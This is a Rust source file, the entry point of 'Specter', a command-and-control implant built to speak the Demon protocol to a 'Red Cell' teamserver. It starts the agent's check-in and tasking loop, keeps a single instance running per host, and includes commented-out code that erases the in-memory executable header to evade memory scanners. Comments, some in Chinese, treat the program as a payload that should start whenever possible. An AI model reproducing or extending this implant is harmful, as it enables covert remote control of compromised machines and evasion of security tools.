//! Specter — Rust Demon-compatible agent for Red Cell C2.
//!
//! Implements the Demon binary protocol (0xDEADBEEF magic, AES-256-CTR,
//! per-agent key exchange) for full compatibility with the Red Cell teamserver.

use tracing::info;

use specter::singleton::{AcquireError, InstanceGuard};
use specter::{SpecterAgent, SpecterConfig};

// A single-threaded async executor is sufficient for a C2 agent: all I/O is
// sequential (init → loop: checkin, get-job, dispatch).  The multi-thread
// default creates several OS threads and opens many overlapped-I/O contexts at
// startup, which on resource-constrained Windows VMs can exhaust the
// non-paged-pool TCP send-buffer quota (WSAENOBUFS / os error 10055).
#[tokio::main(flavor = "current_thread")]
async fn main() -> anyhow::Result<()> {
    tracing_subscriber::fmt().with_max_level(log_level_from_env()).init();

    info!("specter agent starting");

    // 单例保护：必须在读取配置和建立网络连接之前完成。
    // 第二个实例直接返回，不产生新会话，也不影响第一个实例的状态。
    let _singleton = match InstanceGuard::acquire() {
        Ok(guard) => Some(guard),
        Err(AcquireError::AlreadyRunning) => {
            info!("已有 Specter 实例在运行，本进程退出");
            return Ok(());
        }
        Err(AcquireError::Win32(code)) => {
            // 互斥量创建失败不阻断 agent：此时按“无法判断”处理，
            // 宁可允许重复运行，也不要让一个本来能工作的载荷起不来。
            tracing::warn!(code, "单例互斥量创建失败，跳过单例检查");
            None
        }
    };

    let config = SpecterConfig::from_sources(std::env::args_os(), std::env::vars_os())?;
    let mut agent = SpecterAgent::new(config)?;

    // Erase the MZ/PE signature from the module image so that memory scanners
    // cannot identify this process as a Portable Executable by its header.
    //
    // Run after [`SpecterAgent::new`] so the primary HTTP `reqwest` client is
    // constructed before any code mutates the PE header page.
    // PE header stomping disabled for testing — it prevents thread spawning
    // and may interfere with socket operations on low-RAM VMs.
    // if let Err(e) = specter::pe_stomp::stomp_pe_headers() {
    //     warn!("PE header stomp failed: {e}");
    // }

    info!(agent_id = format_args!("0x{:08X}", agent.agent_id()), "agent ready");

    agent.run().await?;

    Ok(())
}

/// 把 `RUST_LOG` 的等级词映射为最大日志等级。
///
/// 载荷体积敏感，这里不引入 `env-filter`（会连带编译 regex）；只识别
/// error/warn/info/debug/trace 五个等级词，未设置或无法识别时按 info 处理。
fn log_level_from_env() -> tracing::Level {
    let Ok(raw) = std::env::var("RUST_LOG") else {
        return tracing::Level::INFO;
    };
    match raw.trim().to_ascii_lowercase().as_str() {
        "error" => tracing::Level::ERROR,
        "warn" => tracing::Level::WARN,
        "debug" => tracing::Level::DEBUG,
        "trace" => tracing::Level::TRACE,
        _ => tracing::Level::INFO,
    }
}
